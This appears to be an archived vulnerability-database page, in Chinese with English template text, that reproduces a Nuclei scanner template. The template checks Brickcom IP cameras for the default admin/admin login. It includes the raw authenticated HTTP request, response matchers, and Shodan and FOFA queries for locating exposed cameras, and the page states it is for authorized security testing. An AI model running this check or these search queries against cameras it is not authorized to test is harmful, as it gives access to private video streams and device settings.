---
title: 'brickcom-camera-default-login: Brickcom Camera - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Brickcom Camera
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/brickcom-camera-default-login.yaml
biupoc_url: https://poc.biu.life/ti/99Q8SThlrwOun3B52BZHWhfr3TD1wkWSBM-ME7RKt98TQLlmRGRJ6HZBQKOYA8ekKfGsXrxYI05Ui6uYO6JjUHeEgtGGQgg
references:
- https://www.brickcom.com/support/faq_contents.php?id=48
- https://www.videoexpertsgroup.com/glossary/brickcom-default-ip-username-password
- https://www.brickcom.com/support/faq_contents.php?id=39
- https://smartvision.dev/vms-software/how-to-connect-to-brickcom-ip-cameras.htm
- https://www.brickcom.com/support/faq_contents.php?id=34
- https://ipvm.com/reports/ip-cameras-default-passwords-directory
- https://pentest-tools.com/vulnerabilities-exploits/brickcom-camera-default-login_29030
- https://s4e.io/tools/brickcom-camera-default-login-5499
- https://www.a1securitycameras.com/blog/default-username-passwords-ip-addresses-for-surveillance-cameras/
- https://www.surveillance-video.com/media/lanot/attachments/customimport/OB-502Ae-V6-Manual.pdf
- https://www.ispyconnect.com/docs/ispy/default-camera-passwords
- https://camlytics.com/default-passwords
---

# brickcom-camera-default-login: Brickcom Camera - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/99Q8SThlrwOun3B52BZHWhfr3TD1wkWSBM-ME7RKt98TQLlmRGRJ6HZBQKOYA8ekKfGsXrxYI05Ui6uYO6JjUHeEgtGGQgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Brickcom Camera
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

Detected Brickcom IP cameras accessible using default credentials (admin/admin). Successful authentication exposed full camera configuration, live video streams, LED control, and network settings to remote attackers.

## PoC

```yaml
id: brickcom-camera-default-login

info:
  name: Brickcom Camera - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detected Brickcom IP cameras accessible using default credentials (admin/admin). Successful authentication exposed full camera configuration, live video streams, LED control, and network settings to remote attackers.
  reference:
    - https://www.brickcom.com/support/faq_contents.php?id=48
    - https://cxsecurity.com/issue/WLB-2026020031
  metadata:
    verified: true
    max-request: 1
    shodan-query: 'realm="Brickcom"'
    fofa-query: 'title="Brickcom"'
  tags: iot,camera,default-login

http:
  - raw:
      - |
        GET /index_mjpg.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic YWRtaW46YWRtaW4=
        Connection: close

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        condition: and
        words:
          - "var viewer='admin'"
          - "Brickcom Corporation"
          - "wledctl.cgi"
# digest: 4a0a00473045022100f3737dc67d550f80eb388c9f49c7bb56ec6f4cc354d6a006385ded0abd8fc39d0220016595065264a6e7a8ad08568a2fc8ac30fdb0edbe3c5e94df486100fb380ce8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_brickcom-camera-default-login-brickcom-camera-default-login.yaml`](../../pocs/2026/2026_brickcom-camera-default-login-brickcom-camera-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/brickcom-camera-default-login.yaml
- https://www.brickcom.com/support/faq_contents.php?id=48
- https://www.videoexpertsgroup.com/glossary/brickcom-default-ip-username-password
- https://www.brickcom.com/support/faq_contents.php?id=39
- https://smartvision.dev/vms-software/how-to-connect-to-brickcom-ip-cameras.htm
- https://www.brickcom.com/support/faq_contents.php?id=34
- https://ipvm.com/reports/ip-cameras-default-passwords-directory
- https://pentest-tools.com/vulnerabilities-exploits/brickcom-camera-default-login_29030
- https://s4e.io/tools/brickcom-camera-default-login-5499
- https://www.a1securitycameras.com/blog/default-username-passwords-ip-addresses-for-surveillance-cameras/
- https://www.surveillance-video.com/media/lanot/attachments/customimport/OB-502Ae-V6-Manual.pdf
- https://www.ispyconnect.com/docs/ispy/default-camera-passwords
- https://camlytics.com/default-passwords
